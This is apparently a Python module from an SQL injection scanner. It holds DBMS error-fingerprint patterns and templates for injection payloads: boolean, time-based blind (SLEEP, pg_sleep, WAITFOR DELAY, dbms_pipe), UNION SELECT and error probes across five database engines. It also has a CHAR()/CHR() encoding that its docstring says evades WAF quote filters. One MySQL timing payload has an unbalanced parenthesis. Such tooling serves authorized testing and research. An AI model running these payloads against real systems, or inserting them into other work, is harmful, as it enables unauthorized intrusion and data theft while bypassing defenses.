"""DBMS dialects: payload construction and error fingerprints.

Payloads are full replacement values for an injection point, so the engine
never has to reason about quoting itself: each interesting SQL context
(numeric, single-quoted, double-quoted) has its own templates.
"""
from __future__ import annotations

import re
from dataclasses import dataclass
from typing import Dict, List, Optional, Tuple


@dataclass(frozen=True)
class Pair:
    """A true/false pair for boolean detection, or sleep/control for timing."""

    label: str
    true_value: str
    false_value: str
    technique: str = "boolean"


@dataclass(frozen=True)
class Context:
    name: str
    quote: str
    comment: str
    needs_comment: bool


DBMS_ERRORS: Dict[str, List[str]] = {
    "mysql": [
        "you have an error in your sql syntax",
        "check the manual that corresponds to your mysql",
        "check the manual that corresponds to your mariadb",
        "mysql_fetch_array",
        "warning: mysql",
        "mariadb server",
    ],
    "postgresql": [
        "pg::syntaxerror",
        "syntax error at or near",
        "unterminated quoted string",
        "psql:",
        "postgresql",
        "pg_query",
    ],
    "mssql": [
        "unclosed quotation mark",
        "incorrect syntax near",
        "microsoft ole db provider for sql server",
        "system.data.sqlclient",
        "sqlserver",
        "mssql",
    ],
    "oracle": [
        "ora-0",
        "quoted string not properly terminated",
        "oracle error",
        "oracleexception",
    ],
    "sqlite": [
        "sqlite3",
        "sqlite_error",
        "unrecognized token",
        "sqlite error",
        r'near "[^"]{0,40}":\s*syntax error',
        "no such column",
        "no such table",
        "no such function",
    ],
    "generic": [
        "sql syntax",
        "sqlstate",
        "odbc sql server driver",
        "jdbc",
        "db2 sql error",
        "sybase",
        r"\bsql error\b",
        r"\bsyntax error\b",
    ],
}

_COMPILED = {dbms: [re.compile(p, re.I) for p in pats] for dbms, pats in DBMS_ERRORS.items()}


def match_dbms(text: str) -> List[str]:
    """Return matching DBMS names, most specific first."""
    if not text:
        return []
    found = [dbms for dbms, patterns in _COMPILED.items() if any(p.search(text) for p in patterns)]
    found.sort(key=lambda name: 0 if name != "generic" else 1)
    return found


class Dialect:
    name = "generic"
    label = "Generic SQL"
    comment = "-- -"
    like_ok = True
    subselect_ok = True
    bool_literals_ok = True
    supports_stacked = False

    # -- contexts ---------------------------------------------------------
    def contexts(self, level: int = 1) -> List[Context]:
        contexts = [
            Context("numeric", "", self.comment, False),
            Context("single", "'", self.comment, True),
        ]
        if level >= 2:
            contexts.append(Context("double", '"', self.comment, True))
        return contexts

    # -- boolean ----------------------------------------------------------
    def _logics(self, level: int) -> List[Tuple[str, str, str]]:
        logics: List[Tuple[str, str, str]] = []
        for opname, op in (("and", " AND "), ("or", " OR ")):
            logics.append((opname + "-eq",
                           "{v}" + op + "{q}1{q}={q}1{q}",
                           "{v}" + op + "{q}1{q}={q}2{q}"))
            logics.append((opname + "-gt",
                           "{v}" + op + "{q}2{q}>{q}1{q}",
                           "{v}" + op + "{q}1{q}>{q}2{q}"))
        if level >= 2 and self.like_ok:
            logics.append(("and-like",
                           "{v} AND {q}1{q} LIKE {q}1{q}",
                           "{v} AND {q}1{q} LIKE {q}2{q}"))
        if level >= 3 and self.subselect_ok:
            logics.append(("and-sub", "{v} AND (SELECT 1)=1", "{v} AND (SELECT 1)=2"))
        logics.append(("or-ne", "{v} OR {q}a{q}<>{q}b{q}", "{v} OR {q}a{q}<>{q}a{q}"))
        return logics

    def boolean_pairs(self, value: str, level: int = 1) -> List[Pair]:
        pairs: List[Pair] = []
        for ctx in self.contexts(level):
            for name, true_tpl, false_tpl in self._logics(level):
                if ctx.quote == "" and ("<>" in true_tpl or "LIKE" in true_tpl):
                    continue
                pairs.append(Pair(
                    "%s/%s" % (name, ctx.name),
                    self._fill(true_tpl, ctx, value),
                    self._fill(false_tpl, ctx, value),
                ))
        return pairs

    # -- timing -----------------------------------------------------------
    def time_pairs(self, delay: int = 3, level: int = 1) -> List[Pair]:
        return []

    # -- error ------------------------------------------------------------
    def error_probes(self, value: str) -> List[str]:
        return [value + "'", value + '"', value + ")", value + "' AND '1'='2"]

    # -- literals ---------------------------------------------------------
    def literal(self, text: str, quote_free: bool = False) -> str:
        """Render a string literal, optionally without any quote character.

        Quote-free literals matter because a large class of WAF rules simply
        block ' and "; CHAR()/CHR() keeps payloads valid without them.
        """
        if not quote_free:
            return "'%s'" % text.replace("'", "''")
        if self.name in ("sqlite", "mysql", "mssql", "generic"):
            return "CHAR(%s)" % ",".join(str(ord(char)) for char in text)
        if self.name in ("postgresql", "oracle"):
            return "||".join("CHR(%d)" % ord(char) for char in text)
        return "'%s'" % text.replace("'", "''")

    def literals(self, text: str) -> List[str]:
        """Every string-literal encoding this engine may accept, quoted first."""
        candidates = [self.literal(text, False)]
        if self.name in ("sqlite", "mysql", "mssql", "generic"):
            candidates.append(self.literal(text, True))
        if self.name in ("postgresql", "oracle"):
            candidates.append(self.literal(text, True))
        if self.name == "generic":
            candidates.append("||".join("CHR(%d)" % ord(char) for char in text))
        unique: List[str] = []
        for candidate in candidates:
            if candidate not in unique:
                unique.append(candidate)
        return unique

    # -- union ------------------------------------------------------------
    def union_payloads(self, value: str, columns: int, marker: str, level: int = 1) -> List[str]:
        payloads: List[str] = []
        for literal in self.literals(marker):
            for position in sorted({0, max(0, columns - 1)}):
                cells = ["NULL"] * columns
                cells[position] = literal
                select_list = ",".join(cells)
                for ctx in self.contexts(level)[:2]:
                    payload = "{v}{q} UNION SELECT {cells}".format(v=value, q=ctx.quote, cells=select_list)
                    if ctx.needs_comment:
                        payload += self.comment
                    payloads.append(payload)
        return payloads

    # -- helpers ----------------------------------------------------------
    def _fill(self, template: str, ctx: Context, value: str) -> str:
        text = template.replace("{v}", value).replace("{q}", ctx.quote)
        if ctx.needs_comment:
            text += self.comment
        return text


class MySQL(Dialect):
    name = "mysql"
    label = "MySQL / MariaDB"
    supports_stacked = True

    def time_pairs(self, delay: int = 3, level: int = 1) -> List[Pair]:
        return [
            Pair("sleep-if",
                 "{v}{q} AND IF(1=1,SLEEP({d}),0)",
                 "{v}{q} AND IF(1=2,SLEEP({d}),0)"),
            Pair("sleep-and",
                 "{v}{q} AND SLEEP({d})",
                 "{v}{q} AND 0"),
            Pair("sleep-subquery",
                 "{v}{q} AND (SELECT 1 FROM (SELECT SLEEP({d}))a)",
                 "{v}{q} AND (SELECT 1 FROM (SELECT 0)a)"),
            Pair("if-subquery",
                 "{v}{q} AND (SELECT(1)FROM(SELECT(IF(1=1,SLEEP({d}),0)))a)",
                 "{v}{q} AND (SELECT(1)FROM(SELECT(IF(1=2,SLEEP({d}),0)))a"),
            Pair("benchmark",
                 "{v}{q} AND BENCHMARK(2000000,MD5(1))",
                 "{v}{q} AND 0"),
        ]


class SQLite(Dialect):
    name = "sqlite"
    label = "SQLite"

    def time_pairs(self, delay: int = 3, level: int = 1) -> List[Pair]:
        heavy_rows = max(100000, int(delay) * 3000000)
        return [
            Pair("sleep-udf",
                 "{v}{q} AND CASE WHEN 1=1 THEN SLEEP({d}) ELSE 0 END",
                 "{v}{q} AND CASE WHEN 1=2 THEN SLEEP({d}) ELSE 0 END"),
            Pair("heavy-query",
                 "{v}{q} AND CASE WHEN 1=1 THEN (SELECT count(*) FROM (WITH RECURSIVE c(x) "
                 "AS (SELECT 1 UNION ALL SELECT x+1 FROM c WHERE x<" + str(heavy_rows) +
                 ") SELECT x FROM c)) ELSE 0 END",
                 "{v}{q} AND CASE WHEN 1=2 THEN (SELECT count(*) FROM (WITH RECURSIVE c(x) "
                 "AS (SELECT 1 UNION ALL SELECT x+1 FROM c WHERE x<" + str(heavy_rows) +
                 ") SELECT x FROM c)) ELSE 0 END"),
        ]


class PostgreSQL(Dialect):
    name = "postgresql"
    label = "PostgreSQL"
    supports_stacked = True

    def time_pairs(self, delay: int = 3, level: int = 1) -> List[Pair]:
        return [
            Pair("pg-sleep",
                 "{v}{q} AND 1=(CASE WHEN 1=1 THEN (SELECT 1 FROM pg_sleep({d})) ELSE 1 END)",
                 "{v}{q} AND 1=(CASE WHEN 1=2 THEN (SELECT 1 FROM pg_sleep({d})) ELSE 1 END)"),
        ]


class MSSQL(Dialect):
    name = "mssql"
    label = "Microsoft SQL Server"
    supports_stacked = True
    like_ok = False

    def time_pairs(self, delay: int = 3, level: int = 1) -> List[Pair]:
        return [
            Pair("waitfor",
                 "{v}{q}; IF (1=1) WAITFOR DELAY '0:0:{d}'",
                 "{v}{q}; IF (1=2) WAITFOR DELAY '0:0:{d}'"),
        ]


class Oracle(Dialect):
    name = "oracle"
    label = "Oracle"
    like_ok = False

    def time_pairs(self, delay: int = 3, level: int = 1) -> List[Pair]:
        return [
            Pair("dbms-pipe",
                 "{v}{q} AND 1=CASE WHEN 1=1 THEN dbms_pipe.receive_message(('a'),{d}) ELSE 1 END",
                 "{v}{q} AND 1=CASE WHEN 1=2 THEN dbms_pipe.receive_message(('a'),{d}) ELSE 1 END"),
        ]


class Generic(Dialect):
    name = "generic"
    label = "Generic (probe MySQL/PostgreSQL/SQLite)"

    def time_pairs(self, delay: int = 3, level: int = 1) -> List[Pair]:
        pairs = MySQL().time_pairs(delay, level)
        pairs += PostgreSQL().time_pairs(delay, level)
        pairs += SQLite().time_pairs(delay, level)
        return pairs


_REGISTRY = {
    "mysql": MySQL,
    "mariadb": MySQL,
    "sqlite": SQLite,
    "sqlite3": SQLite,
    "postgresql": PostgreSQL,
    "postgres": PostgreSQL,
    "pgsql": PostgreSQL,
    "mssql": MSSQL,
    "sqlserver": MSSQL,
    "oracle": Oracle,
    "generic": Generic,
}


def get_dialect(name: Optional[str]) -> Dialect:
    if not name:
        return Generic()
    return _REGISTRY.get(name.strip().lower(), Generic)()


def dialect_names() -> List[str]:
    return sorted(_REGISTRY)


def guess_dialect(dbms_matches: List[str]) -> Optional[Dialect]:
    for candidate in dbms_matches:
        if candidate in _REGISTRY:
            return get_dialect(candidate)
    return None
